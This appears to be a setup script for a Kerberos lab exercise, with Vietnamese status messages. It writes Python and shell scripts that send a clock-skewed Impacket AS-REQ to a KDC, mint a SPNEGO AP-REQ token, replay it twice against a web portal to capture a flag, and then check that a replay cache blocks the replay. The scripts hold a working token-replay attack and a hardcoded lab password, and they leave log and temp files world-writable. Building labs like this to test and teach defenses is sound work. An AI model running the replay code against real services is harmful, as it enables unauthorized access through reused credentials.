#!/bin/bash
PASSWORD=$1
USER=$2

echo $PASSWORD | sudo -S chown alice:alice /home/alice 2>/dev/null || true
echo $PASSWORD | sudo -S sh -c 'grep -q "kdc.lab.lan" /etc/hosts || echo "172.25.0.10 kdc.lab.lan kdc" >> /etc/hosts'
echo $PASSWORD | sudo -S sh -c 'grep -q "web.lab.lan" /etc/hosts || echo "172.25.0.20 web.lab.lan web" >> /etc/hosts'
echo $PASSWORD | sudo -S sh -c 'grep -q "client.lab.lan" /etc/hosts || echo "172.25.0.50 client.lab.lan client" >> /etc/hosts'

# Real Clock Skew > 300s test against KDC using Impacket getKerberosTGT with +600s offset
cat <<'EOFSKEW' > /home/alice/test_clock_skew.py
#!/usr/bin/env python3
import datetime, sys
from impacket.krb5 import constants, kerberosv5 as kv5
from impacket.krb5.types import Principal

_REAL_DT = datetime.datetime
_REAL_TD = datetime.timedelta

class SkewedDateTime(_REAL_DT):
    @classmethod
    def utcnow(cls):
        return _REAL_DT.utcnow() + _REAL_TD(seconds=600)

class SkewedModule:
    datetime = SkewedDateTime
    timedelta = _REAL_TD

kv5.datetime = SkewedModule

clientName = Principal("alice", type=constants.PrincipalNameType.NT_PRINCIPAL.value)
print("[*] Sending pre-auth AS-REQ with +600s skewed timestamp (limit=300s) to KDC 172.25.0.10:88...")
try:
    kv5.getKerberosTGT(clientName, "AlicePass2026!", "LAB.LAN", "", "", kdcHost="172.25.0.10")
    print("[-] Unexpectedly succeeded without skew rejection")
    sys.exit(1)
except Exception as e:
    msg = str(e)
    print("[+] Real KDC Response:", msg)
    if "KRB_AP_ERR_SKEW" in msg or "Clock skew too great" in msg:
        sys.exit(0)
    sys.exit(2)
EOFSKEW
chown alice:alice /home/alice/test_clock_skew.py
chmod 755 /home/alice/test_clock_skew.py

# Real SPNEGO AP-REQ token replay test via ctypes libgssapi_krb5.so.2
cat <<'EOFREP' > /home/alice/test_spnego_replay.py
#!/usr/bin/env python3
import base64, ctypes, sys, urllib.request, urllib.error

libgss = ctypes.CDLL("libgssapi_krb5.so.2")

class GssBufferDesc(ctypes.Structure):
    _fields_ = [("length", ctypes.c_size_t), ("value", ctypes.c_void_p)]

GSS_C_NT_HOSTBASED_SERVICE = ctypes.c_void_p.in_dll(libgss, "GSS_C_NT_HOSTBASED_SERVICE")

libgss.gss_import_name.argtypes = [ctypes.POINTER(ctypes.c_uint32), ctypes.POINTER(GssBufferDesc), ctypes.c_void_p, ctypes.POINTER(ctypes.c_void_p)]
libgss.gss_import_name.restype = ctypes.c_uint32
libgss.gss_init_sec_context.argtypes = [
    ctypes.POINTER(ctypes.c_uint32), ctypes.c_void_p, ctypes.POINTER(ctypes.c_void_p),
    ctypes.c_void_p, ctypes.c_void_p, ctypes.c_uint32, ctypes.c_uint32,
    ctypes.c_void_p, ctypes.c_void_p, ctypes.POINTER(ctypes.c_void_p),
    ctypes.POINTER(GssBufferDesc), ctypes.POINTER(ctypes.c_uint32), ctypes.POINTER(ctypes.c_uint32)
]
libgss.gss_init_sec_context.restype = ctypes.c_uint32
libgss.gss_release_buffer.argtypes = [ctypes.POINTER(ctypes.c_uint32), ctypes.POINTER(GssBufferDesc)]
libgss.gss_release_name.argtypes = [ctypes.POINTER(ctypes.c_uint32), ctypes.c_void_p]

svc = b"HTTP@web.lab.lan"
svc_buf = GssBufferDesc(len(svc), ctypes.cast(ctypes.c_char_p(svc), ctypes.c_void_p))
minor = ctypes.c_uint32(0)
target_name = ctypes.c_void_p(0)
major = libgss.gss_import_name(ctypes.byref(minor), ctypes.byref(svc_buf), GSS_C_NT_HOSTBASED_SERVICE, ctypes.byref(target_name))
assert major == 0, f"gss_import_name failed: {major}"

ctx = ctypes.c_void_p(0)
out_tok = GssBufferDesc(0, None)
major = libgss.gss_init_sec_context(
    ctypes.byref(minor), None, ctypes.byref(ctx), target_name, None,
    0, 0, None, None, None, ctypes.byref(out_tok), None, None
)
assert major in (0, 1), f"gss_init_sec_context failed: major={major} minor={minor.value}"
tok_b64 = base64.b64encode(ctypes.string_at(out_tok.value, out_tok.length)).decode()
libgss.gss_release_buffer(ctypes.byref(minor), ctypes.byref(out_tok))
libgss.gss_release_name(ctypes.byref(minor), target_name)

def send_token(attempt):
    req = urllib.request.Request("http://web.lab.lan/portal/", headers={"Authorization": f"Negotiate {tok_b64}"})
    try:
        with urllib.request.urlopen(req, timeout=5) as resp:
            body = resp.read().decode("utf-8", errors="ignore")
            flag = "FLAG_REPLAY_SSO_339182" in body
            print(f"    Attempt #{attempt}: HTTP {resp.status} (Flag={flag})")
            return resp.status, flag
    except urllib.error.HTTPError as e:
        print(f"    Attempt #{attempt}: HTTP {e.code} Unauthorized (Replay Rejected!)")
        return e.code, False

print(f"[*] Minted single SPNEGO AP-REQ token ({len(tok_b64)} chars b64) for HTTP/web.lab.lan")
c1, f1 = send_token(1)
c2, f2 = send_token(2)
sys.exit(0 if (c1 == 200 and c2 == 200) else (10 if (c1 == 200 and c2 == 401) else 1))
EOFREP
chown alice:alice /home/alice/test_spnego_replay.py
chmod 755 /home/alice/test_spnego_replay.py

cat <<'EOFMATRIX' > /home/alice/run_replayskew_matrix.sh
#!/bin/bash
LOG="/home/alice/.replayskew_verified.log"
echo "======================================================================"
echo "  KERBEROS REPLAY ATTACK & CLOCK SKEW AUDIT (REAL KDC & APACHE)"
echo "======================================================================"
> "$LOG"

echo "[*] Đăng nhập alice@LAB.LAN và kiểm tra Web SSO với đồng hồ chuẩn..."
kdestroy 2>/dev/null || true
echo "AlicePass2026!" | kinit alice@LAB.LAN
klist | tee /tmp/klist.txt
chmod 666 /tmp/klist.txt
curl -s --negotiate -u : http://web.lab.lan/portal/ > /tmp/replayskew_web_response.txt
chmod 666 /tmp/replayskew_web_response.txt
if grep -q "FLAG_REPLAY_SSO_339182" /tmp/replayskew_web_response.txt; then
    echo "[+] Web SSO trả phản hồi hợp lệ (FLAG_REPLAY_SSO_339182)."
fi

echo ""
echo "[*] Gửi yêu cầu AS-REQ lệch đồng hồ +600s (> ngưỡng 300s) tới KDC..."
if python3 /home/alice/test_clock_skew.py; then
    echo "CLOCK_SKEW_REJECTED_SUCCESS" >> "$LOG"
    echo "[+] KDC từ chối gói tin lệch thời gian +600s (KRB_AP_ERR_SKEW)."
fi

echo ""
echo "[*] Kiểm tra phát lại token SPNEGO AP-REQ khi Web tắt Replay Cache (KRB5RCACHETYPE=none)..."
python3 /home/alice/test_spnego_replay.py
RC3=$?
if [ "$RC3" -eq 0 ]; then
    echo "REPLAY_ATTACK_EXPLOITED_SUCCESS" >> "$LOG"
    echo "[!] Cảnh báo: Web chấp nhận cùng một token AP-REQ hai lần khi Replay Cache bị tắt."
fi
chmod 666 "$LOG" 2>/dev/null || true
EOFMATRIX
chown alice:alice /home/alice/run_replayskew_matrix.sh
chmod 755 /home/alice/run_replayskew_matrix.sh

cat <<'EOFDEF' > /home/alice/verify_replay_defense.sh
#!/bin/bash
LOG="/home/alice/.replayskew_verified.log"
echo "======================================================================"
echo "  XÁC MINH PHÒNG THỦ REPLAY CACHE (KRB5RCACHETYPE=dfl)"
echo "======================================================================"
echo "AlicePass2026!" | kinit alice@LAB.LAN >/dev/null
python3 /home/alice/test_spnego_replay.py
RC=$?
if [ "$RC" -eq 10 ]; then
    grep -q "REPLAY_CACHE_DEFENSE_SUCCESS" "$LOG" 2>/dev/null || echo "REPLAY_CACHE_DEFENSE_SUCCESS" >> "$LOG"
    echo "[+] Replay Cache đã chặn lượt phát lại token AP-REQ với mã HTTP 401."
else
    echo "[-] Phòng thủ chưa kích hoạt (rc=$RC): hãy chạy rcache-ctl enable trên web trước."
    exit 1
fi

echo "[*] Kiểm tra yêu cầu HTTP Negotiate mới sau khi bật Replay Cache..."
curl -s -w "\nHTTP %{http_code}\n" --negotiate -u : http://web.lab.lan/portal/ | tee /tmp/replayskew_web_response.txt | grep -E "FLAG|HTTP"
klist > /tmp/klist.txt
chmod 666 /tmp/replayskew_web_response.txt /tmp/klist.txt "$LOG" 2>/dev/null || true
EOFDEF
chown alice:alice /home/alice/verify_replay_defense.sh
chmod 755 /home/alice/verify_replay_defense.sh
